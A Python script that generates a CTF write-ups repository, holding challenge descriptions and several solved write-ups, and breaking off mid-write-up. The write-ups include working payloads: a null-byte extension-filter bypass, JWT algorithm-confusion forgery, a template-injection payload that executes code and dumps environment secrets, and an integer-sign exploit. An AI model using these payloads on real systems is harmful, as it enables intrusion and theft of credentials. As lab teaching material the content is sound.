#!/usr/bin/env python3
"""Generates the th-writeups repository content and commits it with one
commit per day of activity, using the real solve dates from the CTF
platform (date only, no minute-level precision)."""
import os
import subprocess
import textwrap

REPO = os.path.dirname(os.path.abspath(__file__))

def slug(name):
    import re
    s = name.lower()
    s = (s.replace("á", "a").replace("é", "e").replace("í", "i")
           .replace("ó", "o").replace("ú", "u").replace("ñ", "n")
           .replace("¿", "").replace("?", "").replace("'", "")
           .replace(",", "").replace(".", "").replace("...", ""))
    s = re.sub(r"[^a-z0-9]+", "-", s).strip("-")
    return s

CATS = {
    "Web": "web",
    "Pwn": "pwn",
    "Reversing": "reversing",
    "Crypto": "crypto",
    "Forensics": "forensics",
    "Misc": "misc",
}

# id, name, category, points, date (YYYY-MM-DD), difficulty, connection, description(EN)
CHALLENGES = [
(2,  "Pulperia Dona Ana", "Web", 200, "2026-12-01", "medium", None,
 "Dona Ana finally put her corner store online. The catalog includes a search feature to find "
 "coffee, sour cream, and salsa without having to call her. It is said that Dona Ana also "
 "digitized the famous tab notebook, but no page displays it. What you are looking for is not "
 "in any line of the notebook, but in how Dona Ana built it."),
(3,  "Respaldo Olvidado", "Web", 200, "2026-12-07", "medium", "http://chals.tropicalhunters.com:9014",
 "The Coopecerro Verde coffee cooperative runs a document repository for its members. For "
 "security, the server only serves Markdown and PDF files. Someone from Sales left a backup "
 "where it should not be. Find it and read it."),
(4,  "Double Free", "Pwn", 200, "2026-12-07", "medium", "nc chals.tropicalhunters.com 9009",
 "A badge allocator reuses freed slots, but does not check whether a slot was already free. "
 "Free the same slot twice and make two badges share memory."),
(5,  "Format String", "Pwn", 100, "2026-12-07", "easy", "nc chals.tropicalhunters.com 9004",
 "The service prints your message with printf and then asks for two keys in hexadecimal. If "
 "you can read the keys the program itself holds in memory, it hands you the flag."),
(6,  "Integer Overflow", "Pwn", 100, "2026-12-07", "easy", "nc chals.tropicalhunters.com 9007",
 "You owe an enormous amount and can only pay between 0 and 100. The sum is carried out in "
 "unsigned 32 bits. Choose the payment that makes the total wrap around to zero."),
(7,  "Out Of Bounds", "Pwn", 100, "2026-12-07", "easy", "nc chals.tropicalhunters.com 9005",
 "A ledger stores a permission flag right before its entries. The index is only validated from "
 "above. Write out of range and trigger the permission."),
(8,  "Preopened Descriptor", "Pwn", 100, "2026-12-07", "easy", "nc chals.tropicalhunters.com 9011",
 "You cannot open new files, but the program already left one open with the secret. Pick the "
 "right descriptor to read it."),
(9,  "Shellcode", "Pwn", 100, "2026-12-07", "easy", "nc chals.tropicalhunters.com 9008",
 "The service executes up to 16 bytes of machine code that you send. Make that code return "
 "0x1337."),
(10, "Signed Conversion", "Pwn", 50, "2026-12-07", "very easy", "nc chals.tropicalhunters.com 9006",
 "The registration rejects groups larger than 16 people, but the comparison is signed and the "
 "later conversion is not. Find the amount that passes the filter and becomes huge."),
(11, "Stack Overflow", "Pwn", 50, "2026-12-07", "very easy", "nc chals.tropicalhunters.com 9002",
 "A request asks for a name and stores an approval flag right next to it. The name is just "
 "text, or so it seems. Connect over netcat and get the request approved."),
(12, "Time Of Check To Time Of Use", "Pwn", 350, "2026-12-07", "hard", "nc chals.tropicalhunters.com 9010",
 "A document vault only allows reading public files. Before reading one, it checks that it is "
 "public and, after a pause, reopens it. Your session can be used from several connections at "
 "once. Make it read the secret."),
(13, "Use After Free", "Pwn", 200, "2026-12-07", "medium", "nc chals.tropicalhunters.com 9003",
 "An object stores a pointer to its delivery function. The program frees it and allocates "
 "another object of the same size. Overwrite that reused object and make the call jump to the "
 "winning function."),
(14, "Cadenas Anchas", "Reversing", 50, "2026-12-06", "very easy", None,
 "During an incident response at a distributor in Heredia, the team found a program called "
 "`cadenas` on a Linux server. According to the administrator it is an internal inventory "
 "tool, but no one remembers installing it. A junior analyst ran `strings` on the binary and "
 "only saw filler messages and a flag that is obviously fake, then closed the ticket. The "
 "senior analyst is not convinced: the program asks for a key, so that key has to be stored "
 "somewhere in the file, though maybe not in the way `strings` looks for it by default. Find "
 "the hidden key inside `cadenas` without running it."),
(15, "Construida en la Pila", "Reversing", 100, "2026-12-06", "easy", None,
 "Incident response recovered `verificador`, a small Linux program that asks for a password "
 "and only answers Correct or Incorrect. Running `strings` on it finds nothing interesting, "
 "yet the program clearly knows the right password. Find out which password it expects by "
 "reading what `main` does."),
(16, "El Guardian de Python", "Reversing", 50, "2026-12-06", "very easy", None,
 "A small Python program acts as a guardian behind a secret door, asking for a password and "
 "rejecting anyone who does not type the right one. Its author left the full source code, "
 "`guardian.py`, out in the open, confident that the password is not written in it. Read the "
 "guardian's code, understand how it checks what you type, and find the password."),
(17, "Empaquetado", "Reversing", 100, "2026-12-06", "easy", None,
 "An audit at PixelWorks turned up a Linux executable called `empaquetado` on the backup "
 "server. Running it asks for a numeric access code. The team found almost no readable "
 "strings inside the file, as if the program were empty inside, even though it runs "
 "perfectly. Find the access code and obtain the secret the program shows when it receives it, "
 "using only the binary."),
(18, "Login del Cliente", "Reversing", 50, "2026-12-06", "very easy", None,
 "Cafetal Cloud, a Costa Rican cloud billing startup, just launched its customer portal, "
 "advertising that passwords never leave the browser since there is no server-side check. "
 "A customer forgot their password and sent over a copy of the login page, `login.html`. Get "
 "into the portal; the password that triggers the Access granted message is the flag."),
(19, "Serpiente Compilada", "Reversing", 100, "2026-12-06", "easy", None,
 "A compromised system yielded a small password checker written in Python. The source was "
 "deleted and only the compiled file, `serpiente.pyc` (Python 3.12), survived, along with a "
 "colleague's disassembly in `serpiente_dis.txt`. Understand what the checker does and "
 "recover the password it accepts."),
(20, "Uno por Uno", "Reversing", 100, "2026-12-06", "easy", None,
 "An old digital vault, a Linux program called `boveda`, asks for a key and answers Correct or "
 "Incorrect. A note from its author says the vault never stores the whole key anywhere; it "
 "checks it piece by piece. Find the key that opens the vault, in the format TH{...}, without "
 "guessing."),
(21, "Layers", "Crypto", 50, "2026-12-04", "very easy", None,
 "There is no key in this challenge. Only layers."),
(22, "Modular Undo", "Crypto", 100, "2026-12-04", "easy", None,
 "A secret number was multiplied by a, had b added to it, and was reduced modulo a prime p. "
 "You have every value except the secret."),
(23, "One Byte", "Crypto", 50, "2026-12-04", "very easy", None,
 "A message encrypted with XOR. The key is quite short."),
(24, "Repeat After Me", "Crypto", 100, "2026-12-04", "easy", None,
 "A flag encrypted with XOR and a multi-byte key that repeats. You already know what a flag "
 "looks like."),
(25, "Short Message", "Crypto", 200, "2026-12-04", "medium", None,
 "RSA with a 2048-bit modulus that nobody is going to factor. You only have n, e, and c."),
(26, "Archivo Equivocado", "Forensics", 50, "2026-12-06", "very easy", None,
 "An employee of PixelWorks left the company last week. Before leaving, he saved a file in "
 "the Case 0455 investigation folder and, for some reason, renamed it. Word refuses to open "
 "`informe_final.doc`, claiming the document is damaged. Find out what the file really is and "
 "read its contents by trusting its actual bytes, not its name."),
(27, "Conversacion Interceptada", "Forensics", 100, "2026-12-06", "easy", None,
 "A monitoring drill at NovaTech Labs captured a few seconds of traffic from a workstation on "
 "the internal network: name lookups, a couple of pings, and a short conversation with the "
 "company's internal portal. Follow the full conversation in a traffic analysis tool and find "
 "the message that contains the flag."),
(28, "El Script Olvidado", "Forensics", 50, "2026-12-06", "very easy", None,
 "While cleaning up an already closed incident folder at NovaTech Labs, the support team "
 "found a PowerShell script left behind by the night-shift technician. It looks like routine "
 "maintenance, but one of its variables holds text that cannot be read at a glance. Read the "
 "script without running it and recover that note."),
(29, "Evidencia Comprimida", "Forensics", 100, "2026-12-06", "easy", None,
 "Incident response at Archivo Delta collected the files from workstation 07 after an "
 "employee reported unusual access to the lookup application: shift notes, an inventory, "
 "correspondence, and a program's configuration, all inside a compressed package. Find the "
 "access code left stored inside the evidence."),
(30, "Mensaje Hexadecimal", "Forensics", 50, "2026-12-01", "very easy", None,
 "A note found on a researcher's desk during the review of room 2B of Operation Eclipse is "
 "mostly plain text, except for a block of characters at the bottom that mean nothing at "
 "first glance. Find out what that block says and recover the key written there."),
(31, "PowerShell Mystery", "Forensics", 100, "2026-12-06", "easy", None,
 "A scheduled task on the Proyecto Aurora reporting server ran a script, "
 "`tarea_programada.ps1`, that looks like a harmless weekly routine but is suspected of "
 "hiding an internal note that never made it into the reports. Analyze the script without "
 "running it and recover the hidden message."),
(32, "Registro Nocturno", "Forensics", 50, "2026-12-06", "very easy", None,
 "The Archivo Delta internal portal logs every login and automated task. Something odd "
 "happened during the night of March 14 to 15, 2026. Read the full log for that night, find "
 "the entry that does not fit, and recover the evidence recorded in it."),
(33, "El Paquete Secreto", "Misc", 100, "2026-12-06", "easy", None,
 "A PixelWorks designer mistakenly sent a poster sketch, `boceto_final.jpg`, to the wrong "
 "mailing list. The image opens without problems, but a colleague warned that the file "
 "carries more than an image should. Find out what else travels inside it."),
(34, "Fragmentos de Color", "Misc", 100, "2026-12-06", "easy", None,
 "An art collective published a digital work, `obra_prisma.png`, and one of its members "
 "hinted on social media that not everything she paints is visible at first glance. Examine "
 "the image and find the message hidden among its color tones."),
(35, "Frecuencia Perdida", "Misc", 100, "2026-12-06", "easy", None,
 "The radio operator of Operacion Eclipse disappeared the same night the signal was lost, "
 "leaving behind only a recording, `ultima_transmision.wav`, full of static and high-pitched "
 "chirps. Recover the final message hidden in the transmission."),
(36, "Imagen Sospechosa", "Misc", 50, "2026-12-06", "very easy", None,
 "A seemingly ordinary corporate banner, `banner_portal.jpg`, was uploaded to NovaTech Labs's "
 "internal portal outside business hours from an unrecognized account. Find out what the file "
 "really hides."),
(37, "La Fotografia Protegida", "Misc", 100, "2026-12-06", "easy", None,
 "A glaciology researcher returned from base camp without her notebook, only a photograph, "
 "`expedicion.jpg`, and a cryptic note that everything needed is inside the photo, including "
 "the key. Recover the field diary stored in the file and the verification code inside it."),
(38, "La Ultima Nota", "Misc", 50, "2026-12-06", "very easy", None,
 "A missing photographer's last session left behind a single image, `ultima_foto.jpg`, of a "
 "sunset. Colleagues insist he always left notes in his photos. Find the message he left "
 "before disappearing, using only standard system tools."),
(39, "Mensaje del Fotografo", "Misc", 50, "2026-12-06", "very easy", None,
 "A journalist disappeared days before publishing his report, leaving only a night photo of "
 "the city, `reportaje.jpg`. Recover the note he left, which travels alongside the pixels "
 "rather than inside them."),
(40, "Carne de Socio", "Web", 200, "2026-12-07", "medium", "http://chals.tropicalhunters.com:9013",
 "Soda La Negra launched its online membership club. Anyone can enter with a guest card, but "
 "only the owner, Dona Chepa, can see the club's reward. Membership cards are signed with "
 "RSA, so supposedly nobody can forge one. Obtain a card in the name of Dona Chepa."),
(41, "Common Pass", "Crypto", 200, "2026-12-04", "medium", None,
 "AES-256-CBC. The key is 32 bytes of SHA-256 entropy, derived from a password the admin "
 "knew by heart."),
(42, "Polyalphabet", "Crypto", 100, "2026-12-04", "easy", None,
 "A long message encrypted with a short keyword that repeats. Three hundred years ago this "
 "was called unbreakable."),
(43, "Same Prime", "Crypto", 100, "2026-12-04", "easy", None,
 "RSA with a 1024-bit modulus. The prime generator had a bug."),
(44, "Small Primes", "Crypto", 50, "2026-12-04", "very easy", None,
 "RSA, but someone skimped on the size of the primes."),
(45, "Wheel Spin", "Crypto", 50, "2026-12-04", "very easy", None,
 "Someone spun the wheel and wrote something down. They did not leave the wheel behind, but "
 "there are only 25 possible spins."),
(46, "EduLab - Las Notas de Manuel", "Web", 100, "2026-12-01", "easy", "http://chals.tropicalhunters.com:9015",
 "EduLab is AeroCampus's virtual campus. In the My Grades module, each student should only "
 "see their own grades, but the page looks up grades by numeric student id. Find another "
 "student's id (Manuel) and read the private remark on his Operational Security exam."),
(47, "EduLab - Ascenso a Administrador", "Web", 100, "2026-12-01", "easy", "http://chals.tropicalhunters.com:9015",
 "Inside the EduLab campus, a student's session is stored in a JWT cookie whose user_level "
 "field states the role. The admin panel at /admin is only visible to administrators. Check "
 "how the server validates that token and get into the admin panel."),
(48, "EduLab - La Resena del Profesor", "Web", 100, "2026-12-01", "easy", "http://chals.tropicalhunters.com:9015",
 "The Meteorology course on the EduLab campus allows reviews, which the professor checks "
 "using his own session. His session cookie is readable from JavaScript. Publish a review "
 "that exfiltrates the professor's cookie to the campus monitoring panel and decode the "
 "resulting token."),
(49, "EduLab - El Archivo Oculto", "Web", 100, "2026-12-01", "easy", "http://chals.tropicalhunters.com:9015",
 "The Materials section of the EduLab campus serves course files by name through a download "
 "endpoint. A sibling folder with the answer key is never linked from the interface, and the "
 "file name is concatenated into the path without validation. Escape the public catalog and "
 "read the leaked answer key."),
(50, "EduLab - Certificado a la Medida", "Web", 100, "2026-12-07", "medium", "http://chals.tropicalhunters.com:9015",
 "EduLab's certificate generator lets students preview a certificate from an editable "
 "template with placeholders. The preview endpoint evaluates that template as code."),
(51, "Big Bang", "Reversing", 50, "2026-12-06", "very easy", None,
 "Every great destiny starts with a single point. Run the binary and the universe keeps a "
 "secret inside the executable itself."),
(52, "Stargazer", "Reversing", 100, "2026-12-06", "easy", None,
 "A telescope observes a starry sky. The flag is in plain text inside the binary, but "
 "`strings` will not reveal it, since it is likely built at runtime."),
(53, "Alien Signal", "Reversing", 100, "2026-12-06", "easy", None,
 "An intercepted alien transmission is encrypted with XOR. The printed bytes are already "
 "encrypted; the key is a value inside the code, not a string."),
(54, "Robot", "Reversing", 200, "2026-12-06", "medium", None,
 "A robot processes the flag but never prints it. It is spread across several functions, "
 "each holding its own XOR-encrypted chunk and its own key."),
(55, "KeyForge", "Reversing", 350, "2026-12-06", "hard", None,
 "The program forges a key and decrypts the flag, but first waits seven days. A debugger is "
 "needed to reach the decryption step without waiting a week."),
(56, "Rooms", "Reversing", 200, "2026-12-06", "medium", None,
 "An explorer walks through ten rooms, each a function hiding a differently encoded piece of "
 "the flag (XOR, base64, ROT13, hex, and so on). The program never prints it."),
(57, "Chip", "Reversing", 350, "2026-12-06", "hard", None,
 "A chip transmits data. The routine that decrypts the flag is a block of machine code "
 "executed on the fly, which a decompiler sees only as data."),
(58, "Tree", "Reversing", 350, "2026-12-06", "hard", None,
 "Four subroutines each print a piece of the flag, but the program never calls them, and some "
 "check a register that must be modified to pass."),
(59, "Cow", "Reversing", 200, "2026-12-06", "medium", None,
 "A validator checks a system of constraints (sums, differences, XOR) over the bytes of an "
 "input. Only one string satisfies them all."),
(60, "Tu Aguinaldo Esta Retenido", "Misc", 50, "2026-12-01", "very easy", None,
 "Santa went missing overnight, and shortly after, the workshop's elves received a message "
 "claiming their year-end bonus was on hold, to be confirmed through a short link. The "
 "link-shortening service's full log and a set of forwarded text messages are provided to "
 "trace where the link really leads and what its creator was carrying."),
(61, "Una Carta de Santa... con Faltas", "Forensics", 50, "2026-12-02", "very easy", None,
 "Right after Santa's disappearance, every elf received a letter claiming to be from Santa, "
 "asking them to reset their passwords before midnight, full of typos Santa would never make. "
 "Analyze the full email, `correo_santa.eml`, to find who really sent it, where it came from, "
 "and what its authors left hidden inside."),
(62, "La Jugueteria Clonada", "Web", 50, "2026-12-03", "very easy", None,
 "A fake official store appeared, selling wooden toys with free shipping, and some elves "
 "already made purchases there. A recorded browsing session of a test purchase with a fake "
 "card, `visita_tienda.har`, is provided to determine what really happens when a customer "
 "pays, where the data goes, and whether the operator left any note for their employer."),
(63, "La Receta de Galletas de Mama Claus", "Crypto", 50, "2026-12-04", "very easy", None,
 "Someone broke into the recipe book backup and tampered with the card for Mama Claus's "
 "gingerbread cookies, which she scrambled with her old typewriter following a method she no "
 "longer remembers, except for a hint written at the top of the card. Recover the full "
 "recipe from `receta_cifrada.txt`, along with any margin notes left by the intruder."),
(64, "Las Luces del Arbol Hablan", "Misc", 50, "2026-12-06", "very easy", None,
 "The lights on the workshop's Christmas tree started blinking in an unusual pattern "
 "overnight, as if reprogrammed on purpose. A phone recording of the tree, `arbol.gif`, is "
 "provided to decode whatever message is being sent and who is signing it."),
(65, "Quien Borro la Lista", "Forensics", 100, "2026-12-06", "medium", None,
 "The workshop's master list of who has been good or bad vanished from the main server "
 "shortly after Santa left with the sleigh. The domain controller's security events for "
 "those hours, `dc_eventos.jsonl`, are provided to determine who got in, from which machine, "
 "and exactly what they did, including anything exfiltrated before the deletion."),
(66, "La USB del Establo", "Forensics", 100, "2026-12-07", "easy", None,
 "A USB drive used by the reindeer keepers for veterinary photos was found abandoned in the "
 "stable, apparently used overnight by someone else through the back door, around the same "
 "time a temporary worker went missing. An exact image of the drive, `usb_establo.img`, is "
 "provided to reconstruct what happened on it before it was left behind."),
(67, "Regalo Dentro de Regalo", "Misc", 100, "2026-12-08", "easy", None,
 "An unmarked box showed up in the returns mailbox. Nobody ordered it, nobody wants it, and "
 "nobody dares open it. Inside there is another thing, and inside that another, and so on. "
 "Someone also locked the last layers. The file `caja_sospechosa.zip` is provided to reach "
 "the bottom of the box and recover the route some mischievous elves planned."),
(68, "El Muñeco que Llama a Casa", "Reversing", 100, "2026-12-09", "easy", None,
 "Chispa brings a talking doll to the workshop. It plays Christmas phrases when squeezed, "
 "but the firewall has seen strange outbound traffic from the test area every night "
 "since the new batch arrived. Inspect `MunecoParlante.jar` to find out where the doll "
 "would call, where it would call from, what it would say, and who it works for."),
(69, "Villancico con Tonos", "Misc", 100, "2026-12-10", "easy", None,
 "The North Pole radio played Silent Night at three in the morning, when the station "
 "was supposed to be off the air. Chispa recorded the broadcast and noticed beeps mixed "
 "into the carol. Analyze `radio_polo.wav` to recover the hidden message and find out "
 "where they plan to take Santa."),
(70, "La Invitacion Equivocada", "Web", 100, "2026-12-15", "easy",
 "http://chals.tropicalhunters.com:9016",
 "Chispa runs in with coffee spilled on her sleeve: the Troublemakers are throwing a "
 "Christmas Eve posada and one of their elves sent the invitation to the wrong person. "
 "The personal link only shows Sloty's own guest entry, but if there is a party there is "
 "a guest list, and the gang leader has to be on it. Find out who is going, what they "
 "were asked to bring, and what instructions only the leader received."),
(71, "La Red del Taller", "Forensics", 150, "2026-12-15", "medium", None,
 "The firewall swears nothing left the workshop's network overnight: no odd downloads, "
 "no emails with attachments, no connections to strange sites. But the temporary elf's "
 "machine was unusually chatty with the domain controller right before midnight. "
 "Analyze `taller.pcap`, find out what actually left, and rebuild it."),
(72, "La Hora del Alumbrado", "Forensics", 200, "2026-12-15", "medium", None,
 "The workshop's lights flickered all night like a discotheque and nobody admits to "
 "touching the lighting controller. A full triage of the machine is provided: its "
 "scheduled tasks, its log, the firewall log, and its configuration. The controller and "
 "its logs run in UTC. Reconstruct the whole story: what happened, at what time, who "
 "scheduled it, and what they hid in those lights."),
(73, "Prueba de Vida", "Crypto", 100, "2026-12-15", "easy",
 None,
 "A ransom note arrives at the workshop's mailbox claiming Santa is being held, with a "
 "'proof of life' photo attached. The kidnappers boast that the picture was run through "
 "their own 9-letter cipher, the same one they use for everything, and that nobody has "
 "ever broken it. Open `prueba_de_vida.png.carbon` and see for yourself."),
(74, "El PDF Tiene Historial", "Forensics", 100, "2026-12-15", "easy", None,
 "The ransom demands arrive as a PDF sent from an account inside the workshop: cookies, "
 "the sleigh, taking Krampus off the naughty list, the usual. The file is heavier than a "
 "single page should be, and its modification date does not match its creation date: "
 "someone wrote it, thought better of it, and corrected it before sending. Recover what "
 "`exigencias.pdf` said before it was fixed."),
(75, "Tres Elfos, Un Mismo Mensaje", "Crypto", 200, "2026-12-16", "medium", None,
 "The workshop's mail server intercepted three emails from the Boss of the Troublemakers. "
 "They went to three different elves in the gang, and all three carry the same order, the "
 "Boss says so himself, overconfident as ever. Each copy is encrypted with its own elf's "
 "RSA public key, and the keys are large. Security says a single copy is hopeless, but "
 "there is not one copy: there are three. Recover the order from `ordenes.txt`."),
(76, "La Nariz de Rodolfo", "Reversing", 200, "2026-12-17", "medium", None,
 "Rodolfo's beacon kept logging its position even after the sleigh went off the grid. "
 "Chispa brings two files: the little program the beacon uses to encrypt its logs, and "
 "the last entry it managed to write before it stopped. The reindeer say it encrypts with "
 "something 'almost normal', with one small change that breaks it if treated like the "
 "usual cipher. Work out the algorithm and the key, and read that last log from "
 "`bitacora.log.enc`."),
(77, "Una Foto por Radio", "Misc", 200, "2026-12-18", "medium", None,
 "The Troublemakers are broadcasting something over the pole's radio again: first a "
 "little carol-like tune, then a weird noise, half beep, half buzz, that is clearly not "
 "music. The old reindeer say that's how radio amateurs used to send postcards: hiding "
 "pictures inside sound. Chispa recorded the whole broadcast. Find the image hidden in "
 "that strange stretch of `radio_polo_2.wav`."),
(78, "Llave Ajena", "Forensics", 200, "2026-12-19", "medium", None,
 "One of the delivery servers is acting up: every ten minutes, since the night Santa left, "
 "it wakes up on its own and does something nobody scheduled. Chispa pulled a partial disk "
 "image: access keys, system configuration, and a few logs. Work out how the intruder kept "
 "their access, what they leave running to stay in, and whether they hid a message for "
 "their boss, from `servidor_reparto.tar.gz`."),
(79, "Jefe por un Dia", "Web", 100, "2026-12-20", "easy",
 "http://chals.tropicalhunters.com:9017",
 "Chispa snuck into the Troublemakers' internal panel, the one where they organize their "
 "guard shifts, but it only let her register as a plain new elf. With that role she can "
 "barely see her own little profile; the Christmas Eve guard board only opens for the "
 "gang's boss. The service restarts itself every so often. Find a way to pass yourself off "
 "as the boss long enough to open the December 24th board and see which shift they plan to "
 "leave uncovered."),
(80, "La Maquina de Carbon", "Pwn", 200, "2026-12-21", "medium", "nc chals.tropicalhunters.com 9018",
 "Chispa and Sloty reach the hill and find Krampus' machine, the one that swaps good gifts "
 "for coal, running inside a cabin with no visible off switch. It only exposes a small panel "
 "that asks for a new label and nothing else, but the reindeer swear that feeding it a label "
 "longer than it expects confuses the machine into doing something it should not. Connect "
 "over the network, convince it to shut down, and bring back whatever it leaves behind when "
 "it stops."),
(81, "El Candado del Trineo", "Reversing", 350, "2026-12-22", "hard", None,
 "Krampus locked the sleigh with a small device that asks for a password and gives up no hint "
 "if you get it wrong. The reindeer say that inside it builds a kind of little machine that "
 "chews the password with odd steps, named after frost and mist, and only opens if everything "
 "lines up. Take that machine apart, work out the password it expects, and read what it keeps "
 "inside."),
(82, "El Sobre Lacrado", "Crypto", 350, "2026-12-23", "hard", None,
 "Two of Krampus' orders were intercepted, both signed so no one would doubt they came from "
 "him, and a sealed envelope supposedly holding the plan for the last night arrived along with "
 "them. The envelope is locked and the key seems out of reach, but those two signatures smell "
 "odd, as if whoever signed them carelessly repeated something they should not have. Look "
 "closely at both signatures: if that gives up a way to open the envelope, read what they plan "
 "to do with the sleigh at midnight."),
(83, "Operacion Nochebuena", "Web", 350, "2026-12-24", "hard",
 "http://chals.tropicalhunters.com:9019",
 "Chispa sneaks into the panel Krampus uses to run the sleigh's route, but from the public "
 "panel the real controls live elsewhere: an internal dispatch panel that cannot be seen or "
 "reached from outside. The public panel has one quirk, though: to render its route tiles it "
 "fetches images by itself, from whatever server it is told to. Get in as a guest, abuse that "
 "tile fetcher to reach the internal panel, release the sleigh, and finally learn who the "
 "famous 'temporary elf' really was. The service restarts itself every so often."),
(84, "El Rompecabezas de Nochebuena", "Misc", 200, "2026-12-24", "medium", None,
 "A bonus that closes the calendar: beyond the 24 daily doors, a final puzzle. Chispa hands "
 "over the story's epilogue, but it is locked, and the key is the single 24-word sentence "
 "formed by putting the advent pieces in order. Every one of the 24 daily challenges, right "
 "where its flag was, also handed out one numbered piece (\"Pieza NN/24: <word>\"). Gather all "
 "24 words, order them 1 through 24, feed the sentence to the helper, and read how it ends."),
]

# Fully written technical write-ups (verified flags), keyed by challenge id.
WRITEUPS = {}

WRITEUPS[3] = r"""
## Reconnaissance

The site is the public page of a fictional coffee cooperative. The server header
confirms a hand-written Python HTTP server, not a common framework:

```
Server: coopecerroverde-docs Python/3.12.15
```

Only `GET` is implemented; any other method (`HEAD`, `OPTIONS`, `TRACE`) returns the
generic 501 response of `http.server`, confirming a `BaseHTTPRequestHandler` subclass.

Two routes matter:

- `/static/<file>` serves `style.css` and `app.js`, with no extension restriction.
- `/ftp/<file>` serves the document repository, with the extension restriction described
  in the challenge statement.

Requesting `/ftp/` returns an index of exactly five files:

```
acta_asamblea_2025.md
aviso_legal.md
cupones_2025.md
manual_secado_guardiola.pdf
precios_cosecha_2025.md
```

`aviso_legal.md` confirms the stated rule: the server only serves documents in Markdown
(`.md`) and PDF (`.pdf`) format. `acta_asamblea_2025.md`, the minutes of a members'
meeting, gives the key hint: a Sales employee left a backup of last year's coupon file
on the server, containing the master coupon, and it was never deleted.

## Characterizing the filter

Requesting a disallowed extension returns 403; requesting an allowed extension with a
name that does not exist returns 404. This contrast is a clean oracle: it reveals
whether the extension passed the filter before the filesystem is touched.

```
GET /ftp/x.txt   -> 403 Access denied.
GET /ftp/x.md    -> 404 not found.
```

The following bypass attempts all failed, each falling back to 403, confirming the
check is strict:

| Technique | Example | Result |
|---|---|---|
| Uppercase extension | `x.MD`, `x.PDF` | 403 (case sensitive) |
| Double extension | `cupones_2025.md.bak` | 403 (only the final suffix matters) |
| Slash / traversal | `../etc/passwd.md`, `..%2f..%2f` | 403 (any `/` is rejected) |
| Double URL-encoded `../` | `%252e%252e%252f` | passes the filter, but is not decoded a second time, so it resolves to a literal, nonexistent filename (404) |
| Raw null byte | `x.md%00.txt` | 404 (not truncated) |

The conclusion: the filter requires that the decoded path literally end in `.md` or
`.pdf`, and rejects any `/` in the name. Brute-forcing file names (`cupones_2024.md`,
`respaldo_*`, `backup_*`, `ventas_*`, thousands of combinations in Spanish and English
from SecLists wordlists) also produced nothing: the real file was not in any generic
list.

## The vulnerability: double-encoded null byte

The extension check runs on the path after it has been decoded once by the HTTP
library. Opening the file, however, truncates the name at the first null byte, a
classic behavior of code that mixes Python strings with low-level filesystem calls.

The key is to chain two decoding steps:

1. `%2500` in the URL decodes once to `%00` (since `%25` becomes `%`). At that point the
   extension check sees the string `cupones_2024.md.bak%00.md`, which ends in `.md` and
   passes the filter.
2. When the file is opened on disk, that `%00` is interpreted as an actual null byte, and
   the operating system truncates the name there: the file that is actually opened is
   `cupones_2024.md.bak`.

Winning request:

```bash
curl -i --path-as-is \
  "http://chals.tropicalhunters.com:9014/ftp/cupones_2024.md.bak%2500.md"
```

```
HTTP/1.0 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 281

# Cupones del comisariato 2024 (RESPALDO - NO PUBLICAR)

Generados por Ventas para la feria de la cosecha.

- CAFE-TARRAZU-15  (15 % en abono organico)
- DOTA-SECADOR-10  (10 % en repuestos)
- LEON-CORTES-20   (20 % en sacos de yute)
- MAESTRO: TH{cupon_maestro_de_la_cosecha_34}
```

The same request without the trick, `/ftp/cupones_2024.md.bak` (a real `.bak`
extension), returns 403, confirming that the bypass is specifically this double-decode
of the null byte, not a general relaxation of the filter.

## Flag

```
TH{cupon_maestro_de_la_cosecha_34}
```

## Root cause and mitigation

The server decides whether to serve a file (extension check) and how to open it
(filename resolution on disk) using two steps with different decoding and truncation
logic. That mismatch, a filename-interpretation TOCTOU related to classic null-byte
bypasses in PHP and C, lets a string pass the filter under one name and reach the disk
under another. None of this would have mattered if the Sales team had not left the
backup in the same publicly served directory in the first place.

Mitigations: decode the path exactly once, validate the extension on that final
result, and use that same string, unmodified, to resolve the file on disk; explicitly
reject any null byte in the decoded name before any other validation; resolve paths
with `os.path.realpath` and confirm the result stays inside the allowed directory as
defense in depth; and, as an operational rule, never leave backup or temporary files
inside a publicly served directory, regardless of extension.
"""

WRITEUPS[40] = r"""
## Summary

Soda La Negra's membership club issues RSA-signed membership cards and publishes the
public key through a JWKS endpoint (the `n` and `e` values of the RSA key). The server
verifies incoming JWTs without pinning the expected algorithm; it simply trusts the
`alg` field in the token header. That omission enables the classic RS256 to HS256
algorithm confusion attack.

## Exploitation

1. Retrieve the JWKS and the `n` and `e` values of the RSA public key.
2. Reconstruct that public key in PEM format (building the DER/SPKI structure by hand
   from the `n` and `e` bytes, in Python, since no convenience library was available for
   this step).
3. Build a new JWT with header `{"alg":"HS256","kid":...}` and the desired payload
   (in this case, membership in the name of Dona Chepa).
4. Sign `header.payload` with HMAC-SHA256, using the RSA public key's PEM text as if it
   were the HMAC secret.
5. The server, when verifying the token, reuses that same public key as the HMAC
   secret. Since it is the same key used to sign the forged token, the HMAC matches and
   the token is accepted as valid.

## Flag

```
TH{bienvenida_dona_chepa_23}
```
"""

WRITEUPS[50] = r"""
## Summary

EduLab's certificate generator offers an editable template with placeholders such as
`{{ nombre }}`, `{{ curso }}`, and `{{ fecha }}`, plus a preview button that posts the
raw template body to `POST /api/certificates/preview`.

## Vulnerability

The template body is evaluated as a JavaScript expression without any sandboxing.
`{{ 7*7 }}` returns `49`, and `{{ "".constructor.constructor("return process.version")() }}`
confirms the classic Function-constructor escape into arbitrary JavaScript.

## Exploitation

```bash
curl -s -b cookies.txt -X POST http://chals.tropicalhunters.com:9015/api/certificates/preview \
  -H "Content-Type: application/json" \
  -d '{"template":"{{ \"\".constructor.constructor(\"return JSON.stringify(process.env)\")() }}"}'
```

The response dumps the full `process.env`, including `SECRET_FLAG`.

## Flag

```
TH{ssti_plantilla_de_certificado_rce}
```
"""

WRITEUPS[10] = r"""
## Analysis

`main` reads an integer with `atoi()` and runs two checks on the same value `n`:

1. `if (n > 16) reject`, a signed comparison (`jle`), so any negative value passes.
2. `cdqe` sign-extends `n` to 64 bits and compares `n <= 999` with `jbe`, an unsigned
   comparison. A sign-extended negative value (`-1` becomes
   `0xFFFFFFFFFFFFFFFF`) is enormous as unsigned, so it also passes this check and falls
   through to `print_flag()`.

## Exploitation

```bash
printf -- '-1\n' | nc chals.tropicalhunters.com 9006
```

## Flag

```
TH{4GNGl3id7znVhQ0uWT3MGxGD}
```
"""

WRITEUPS[11] = r"""
## Analysis

`main` reserves 16 bytes for the "name" (`rbp-0x20`) and, after 8 bytes of padding, a
4-byte "approval" integer (`rbp-0x10`). The program reads 20 bytes with `read()` without
validating the buffer size, so the last 4 bytes land on the approval integer, which is
